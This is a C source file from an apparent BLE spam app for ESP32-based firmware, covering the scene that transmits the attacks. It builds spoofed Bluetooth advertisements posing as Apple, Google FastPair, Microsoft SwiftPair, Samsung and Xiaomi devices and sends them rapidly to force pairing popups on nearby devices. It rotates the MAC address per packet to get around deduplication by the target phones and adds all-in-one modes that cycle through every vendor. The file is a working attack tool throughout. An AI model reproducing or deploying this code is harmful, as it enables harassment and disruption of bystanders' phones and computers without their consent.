#include "../ble_spam_app.h"
#include "../ble_spam_hal.h"
#include "../ble_spam_payloads.h"
#include "../views/ble_spam_view.h"

#include <esp_log.h>
#include <string.h>

#define TAG BLE_SPAM_LOG_TAG

static const char* attack_short_names[] = {
    [BleSpamAttackAppleDevice] = "Apple Device",
    [BleSpamAttackAppleAction] = "Apple Action",
    [BleSpamAttackAppleNotYourDevice] = "Apple NYD",
    [BleSpamAttackFastPair] = "FastPair",
    [BleSpamAttackSwiftPair] = "SwiftPair",
    [BleSpamAttackSamsungBuds] = "Samsung Buds",
    [BleSpamAttackSamsungWatch] = "Samsung Watch",
    [BleSpamAttackXiaomi] = "Xiaomi",
    [BleSpamAttackPairSpam] = "Pair Spam",
    [BleSpamAttackPairSpamRickroll] = "Pair Spam Rickroll",
    [BleSpamAttackPairSpamCustom] = "Pair Spam Custom",
    [BleSpamAttackKitchenSink] = "Kitchen Sink",
    [BleSpamAttackAppleSink] = "Apple All-In-One",
};

/* Apple sink: the same step scheme as the Kitchen Sink (family = step % COUNT,
 * item = step / COUNT), limited to the Apple payloads ble_spam_payloads.h
 * actually carries: the ProximityPair popup, the NearbyAction modal and the
 * Not-Your-Device popup. The proximity list is split per product line with
 * index tables, so AirPods and AirTag get a guaranteed slot instead of waiting
 * behind the whole list. */
enum {
    AppleSinkAirPods,
    AppleSinkAirTag,
    AppleSinkBeats,
    AppleSinkAction,
    AppleSinkNotYourDevice,
    AppleSinkFamilyCount,
};

static const uint8_t apple_sink_airpods[] = {0, 1, 2, 3, 4, 5, 8, 12, 13, 14};
static const uint8_t apple_sink_airtag[] = {10, 11};
static const uint8_t apple_sink_beats[] = {
    6, 7, 9, 15, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 26,
};

/* Only the three proximity families index apple_devices[] through a table. */
#define APPLE_SINK_INDEXED_FAMILIES 3

static const uint8_t* const apple_sink_devices[APPLE_SINK_INDEXED_FAMILIES] = {
    [AppleSinkAirPods] = apple_sink_airpods,
    [AppleSinkAirTag] = apple_sink_airtag,
    [AppleSinkBeats] = apple_sink_beats,
};

static const uint8_t apple_sink_counts[AppleSinkFamilyCount] = {
    [AppleSinkAirPods] = sizeof(apple_sink_airpods),
    [AppleSinkAirTag] = sizeof(apple_sink_airtag),
    [AppleSinkBeats] = sizeof(apple_sink_beats),
    [AppleSinkAction] = APPLE_ACTION_COUNT,
    /* Not Your Device walks the whole proximity list, same as its own mode. */
    [AppleSinkNotYourDevice] = APPLE_DEVICE_COUNT,
};

/* The index tables point at apple_devices[] by position and must partition it:
 * a changed list would otherwise shift them onto the wrong devices without any
 * compiler complaint. */
_Static_assert(
    APPLE_DEVICE_COUNT == sizeof(apple_sink_airpods) + sizeof(apple_sink_airtag) +
                             sizeof(apple_sink_beats),
    "apple_devices and the Apple sink index tables no longer match");

// Kitchen Sink rotation: one slot per brand family that ble_spam_payloads.h
// actually carries. Reuses the existing payload arrays -- no copies, no new
// buffers. The step counter is app->current_index: family = step % COUNT,
// position inside that family = step / COUNT (so each family walks its own
// list once per full rotation and no extra state is needed).
typedef struct {
    const char* brand;
    uint16_t count;
} BleSpamSinkFamily;

static const BleSpamSinkFamily sink_families[] = {
    {"Apple", APPLE_DEVICE_COUNT},
    {"Apple Action", APPLE_ACTION_COUNT},
    {"Apple NYD", APPLE_DEVICE_COUNT},
    {"Google FastPair", FASTPAIR_MODEL_COUNT},
    {"Microsoft SwiftPair", SWIFTPAIR_NAME_COUNT + SWIFTPAIR_HEADPHONE_COUNT},
    {"Samsung Buds", SAMSUNG_BUDS_COUNT},
    {"Samsung Watch", SAMSUNG_WATCH_COUNT},
    {"Xiaomi", 1},
};

#define SINK_FAMILY_COUNT (sizeof(sink_families) / sizeof(sink_families[0]))

static const uint32_t speed_steps[] = {50, 100, 150, 200, 300, 500};
#define SPEED_STEP_COUNT (sizeof(speed_steps) / sizeof(speed_steps[0]))

static FuriThread* s_spam_thread = NULL;

static uint8_t build_next_payload(BleSpamApp* app, uint8_t* buf) {
    uint8_t len = 0;
    const char* name = "";

    switch(app->attack_type) {
    case BleSpamAttackAppleDevice: {
        uint16_t idx = app->current_index % APPLE_DEVICE_COUNT;
        name = apple_devices[idx].name;
        len = ble_spam_build_apple_proximity(buf, apple_devices[idx].device_id);
        app->current_index = idx + 1;
        break;
    }
    case BleSpamAttackAppleAction: {
        uint16_t idx = app->current_index % APPLE_ACTION_COUNT;
        name = apple_actions[idx].name;
        len = ble_spam_build_apple_nearby_action(buf, apple_actions[idx].action_id, apple_actions[idx].flags);
        app->current_index = idx + 1;
        break;
    }
    case BleSpamAttackAppleNotYourDevice: {
        uint16_t idx = app->current_index % APPLE_DEVICE_COUNT;
        name = apple_devices[idx].name;
        len = ble_spam_build_apple_not_your_device(buf, apple_devices[idx].device_id);
        app->current_index = idx + 1;
        break;
    }
    case BleSpamAttackFastPair: {
        uint16_t idx = app->current_index % FASTPAIR_MODEL_COUNT;
        name = "FastPair";
        len = ble_spam_build_fastpair(buf, fastpair_models[idx]);
        app->current_index = idx + 1;
        break;
    }
    case BleSpamAttackSwiftPair: {
        uint16_t total = SWIFTPAIR_NAME_COUNT + SWIFTPAIR_HEADPHONE_COUNT;
        uint16_t idx = app->current_index % total;
        if(idx < SWIFTPAIR_NAME_COUNT) {
            name = swiftpair_names[idx];
            len = ble_spam_build_swiftpair(buf, swiftpair_names[idx]);
        } else {
            uint16_t hp_idx = idx - SWIFTPAIR_NAME_COUNT;
            name = swiftpair_headphone_names[hp_idx];
            len = ble_spam_build_swiftpair_headphone(buf, swiftpair_headphone_names[hp_idx]);
        }
        app->current_index = idx + 1;
        break;
    }
    case BleSpamAttackSamsungBuds: {
        uint16_t idx = app->current_index % SAMSUNG_BUDS_COUNT;
        name = samsung_buds[idx].name;
        len = ble_spam_build_samsung_buds(buf, samsung_buds[idx].r, samsung_buds[idx].g, samsung_buds[idx].b);
        app->current_index = idx + 1;
        break;
    }
    case BleSpamAttackSamsungWatch: {
        uint16_t idx = app->current_index % SAMSUNG_WATCH_COUNT;
        name = samsung_watches[idx].name;
        len = ble_spam_build_samsung_watch(buf, samsung_watches[idx].watch_id);
        app->current_index = idx + 1;
        break;
    }
    case BleSpamAttackXiaomi:
        name = "Xiaomi Device";
        len = ble_spam_build_xiaomi(buf);
        break;
    case BleSpamAttackPairSpam: {
        uint16_t idx = app->current_index % PAIR_SPAM_DEVICE_COUNT;
        name = pair_spam_device_names[idx];
        len = ble_spam_build_pair_spam(buf, pair_spam_device_names[idx]);
        app->current_index = idx + 1;
        break;
    }
    case BleSpamAttackPairSpamRickroll: {
        uint16_t idx = app->current_index % PAIR_SPAM_RICKROLL_COUNT;
        name = pair_spam_rickroll_names[idx];
        len = ble_spam_build_pair_spam(buf, pair_spam_rickroll_names[idx]);
        app->current_index = idx + 1;
        break;
    }
    case BleSpamAttackPairSpamCustom: {
        name = app->custom_pair_name[0] ? app->custom_pair_name : "Pairable Device";
        len = ble_spam_build_pair_spam(buf, name);
        break;
    }
    case BleSpamAttackKitchenSink: {
        uint16_t step = app->current_index++;
        uint8_t fam = (uint8_t)(step % SINK_FAMILY_COUNT);
        const BleSpamSinkFamily* family = &sink_families[fam];
        uint16_t idx = (uint16_t)((step / SINK_FAMILY_COUNT) % family->count);
        name = family->brand;
        switch(fam) {
        case 0:
            len = ble_spam_build_apple_proximity(buf, apple_devices[idx].device_id);
            break;
        case 1:
            len = ble_spam_build_apple_nearby_action(
                buf, apple_actions[idx].action_id, apple_actions[idx].flags);
            break;
        case 2:
            len = ble_spam_build_apple_not_your_device(buf, apple_devices[idx].device_id);
            break;
        case 3:
            len = ble_spam_build_fastpair(buf, fastpair_models[idx]);
            break;
        case 4:
            if(idx < SWIFTPAIR_NAME_COUNT) {
                len = ble_spam_build_swiftpair(buf, swiftpair_names[idx]);
            } else {
                len = ble_spam_build_swiftpair_headphone(
                    buf, swiftpair_headphone_names[idx - SWIFTPAIR_NAME_COUNT]);
            }
            break;
        case 5:
            len = ble_spam_build_samsung_buds(
                buf, samsung_buds[idx].r, samsung_buds[idx].g, samsung_buds[idx].b);
            break;
        case 6:
            len = ble_spam_build_samsung_watch(buf, samsung_watches[idx].watch_id);
            break;
        default:
            len = ble_spam_build_xiaomi(buf);
            break;
        }
        break;
    }
    case BleSpamAttackAppleSink: {
        uint16_t step = app->current_index++;
        uint8_t fam = (uint8_t)(step % AppleSinkFamilyCount);
        uint16_t idx =
            (uint16_t)((step / AppleSinkFamilyCount) % apple_sink_counts[fam]);
        if(fam == AppleSinkAction) {
            name = apple_actions[idx].name;
            len = ble_spam_build_apple_nearby_action(
                buf, apple_actions[idx].action_id, apple_actions[idx].flags);
        } else {
            const BleSpamAppleDevice* dev;
            if(fam < APPLE_SINK_INDEXED_FAMILIES) {
                dev = &apple_devices[apple_sink_devices[fam][idx]];
                len = ble_spam_build_apple_proximity(buf, dev->device_id);
            } else {
                dev = &apple_devices[idx];
                len = ble_spam_build_apple_not_your_device(buf, dev->device_id);
            }
            name = dev->name;
        }
        break;
    }
    default:
        break;
    }

    strncpy(app->current_device, name, sizeof(app->current_device) - 1);
    app->current_device[sizeof(app->current_device) - 1] = '\0';
    return len;
}

static void spam_send_packet(BleSpamApp* app) {
    ble_spam_hal_stop_adv();
    // Rotate MAC per packet — iOS/Android dedupe identical source addresses,
    // so without this the popup only ever shows once per stack boot.
    ble_spam_hal_set_random_addr();

    uint8_t payload[31];
    uint8_t len = build_next_payload(app, payload);

    if(len > 0) {
        /* The on-screen counter is the only evidence that spam is really
         * transmitting (no usable serial log), so only count a packet the
         * radio accepted. A refused packet used to keep incrementing it while
         * nothing left the antenna. */
        if(ble_spam_hal_set_adv_data(payload, len)) {
            app->packet_count++;
            if(app->packet_count <= 3) {
                ESP_LOGI(TAG, "Cycle %lu: len=%d, device='%s'",
                         (unsigned long)app->packet_count, len, app->current_device);
            }
        } else {
            ESP_LOGW(TAG, "set_adv_data refused packet for '%s'", app->current_device);
        }
    } else {
        ESP_LOGW(TAG, "build_next_payload returned 0!");
    }
}

static int32_t spam_thread_fn(void* arg);

static void spam_thread_start(BleSpamApp* app) {
    s_spam_thread = furi_thread_alloc();
    furi_thread_set_name(s_spam_thread, "BleSpam");
    furi_thread_set_stack_size(s_spam_thread, 4096);
    furi_thread_set_context(s_spam_thread, app);
    furi_thread_set_callback(s_spam_thread, spam_thread_fn);
    furi_thread_start(s_spam_thread);
}

static int32_t spam_thread_fn(void* arg) {
    BleSpamApp* app = arg;
    ESP_LOGI(TAG, "Spam thread started (attack=%d)", app->attack_type);

    while(app->running) {
        spam_send_packet(app);
        furi_delay_ms(app->delay_ms);
    }

    ble_spam_hal_stop_adv();
    ESP_LOGI(TAG, "Spam thread stopped, %lu packets", (unsigned long)app->packet_count);
    return 0;
}

void ble_spam_scene_running_on_enter(void* context) {
    BleSpamApp* app = context;

    app->running = false;
    app->packet_count = 0;
    /* The Apple sink starts on the fastest step the speed ladder already
     * offers (every mode reaches it with Up). Not any lower: one packet costs
     * five synchronous HCI commands plus two fixed 2 ms sleeps, and the
     * controller only repeats a payload every 20-40 ms (SPAM_ADV_ITVL_MIN/MAX).
     * Closer than that to the advertising interval the next payload can replace
     * the previous one between two advertising events, and nothing reports it:
     * the counter would climb while nothing left the antenna. */
    app->delay_ms =
        (app->attack_type == BleSpamAttackAppleSink) ? speed_steps[0] : 100;
    app->current_index = 0;
    app->current_device[0] = '\0';

    if(!ble_spam_hal_start()) {
        ESP_LOGE(TAG, "BLE HAL init failed");
        /* Do not navigate from inside on_enter: previous_scene() re-enters this
         * scene and retries the failed HAL start in a tight loop. Queue the
         * back-out and let the scene manager handle it after on_enter returns. */
        app->running = false;
        view_dispatcher_send_custom_event(
            app->view_dispatcher, BleSpamCustomEventRadioFailed);
        return;
    }

    // Fire the first packet right here instead of waiting for the thread and a
    // 250ms UI tick: the very first frame already shows "spamming" with the
    // payload name, and the first advertisement is already on air.
    spam_send_packet(app);
    app->running = true;
    spam_thread_start(app);

    BleSpamRunningModel* model = view_get_model(app->view_running);
    strncpy(model->attack_name, attack_short_names[app->attack_type], sizeof(model->attack_name) - 1);
    model->attack_name[sizeof(model->attack_name) - 1] = '\0';
    strncpy(model->device_name, app->current_device, sizeof(model->device_name) - 1);
    model->device_name[sizeof(model->device_name) - 1] = '\0';
    model->packet_count = app->packet_count;
    model->delay_ms = app->delay_ms;
    model->running = true;
    view_commit_model(app->view_running, true);

    view_dispatcher_switch_to_view(app->view_dispatcher, BleSpamViewRunning);
}

bool ble_spam_scene_running_on_event(void* context, SceneManagerEvent event) {
    BleSpamApp* app = context;
    bool consumed = false;

    if(event.type == SceneManagerEventTypeCustom) {
        if(event.event == BleSpamCustomEventRadioFailed) {
            scene_manager_previous_scene(app->scene_manager);
            return true;
        }
        if(event.event == BleSpamCustomEventToggle) {
            if(!app->running) {
                app->running = true;
                spam_thread_start(app);
            } else {
                app->running = false;
                if(s_spam_thread) {
                    furi_thread_join(s_spam_thread);
                    furi_thread_free(s_spam_thread);
                    s_spam_thread = NULL;
                }
            }
            // Reflect pause/resume on this frame instead of on the next tick.
            BleSpamRunningModel* model = view_get_model(app->view_running);
            model->running = app->running;
            view_commit_model(app->view_running, true);
            consumed = true;
        } else if(event.event == BleSpamCustomEventSpeedUp) {
            for(int i = SPEED_STEP_COUNT - 1; i >= 0; i--) {
                if(speed_steps[i] < app->delay_ms) {
                    app->delay_ms = speed_steps[i];
                    break;
                }
            }
            consumed = true;
        } else if(event.event == BleSpamCustomEventSpeedDown) {
            for(size_t i = 0; i < SPEED_STEP_COUNT; i++) {
                if(speed_steps[i] > app->delay_ms) {
                    app->delay_ms = speed_steps[i];
                    break;
                }
            }
            consumed = true;
        }
    } else if(event.type == SceneManagerEventTypeTick) {
        BleSpamRunningModel* model = view_get_model(app->view_running);
        model->packet_count = app->packet_count;
        model->delay_ms = app->delay_ms;
        model->running = app->running;
        strncpy(model->device_name, app->current_device, sizeof(model->device_name) - 1);
        model->device_name[sizeof(model->device_name) - 1] = '\0';
        view_commit_model(app->view_running, true);
    }

    return consumed;
}

void ble_spam_scene_running_on_exit(void* context) {
    BleSpamApp* app = context;

    if(app->running) {
        app->running = false;
        if(s_spam_thread) {
            furi_thread_join(s_spam_thread);
            furi_thread_free(s_spam_thread);
            s_spam_thread = NULL;
        }
    }

    // Stop advertising but KEEP the controller up, so returning here for another
    // attack reuses it (no leak-prone init/deinit cycle). Full teardown happens
    // in scene_main on_enter when the user leaves the spam section entirely.
    ble_spam_hal_stop_adv();
}
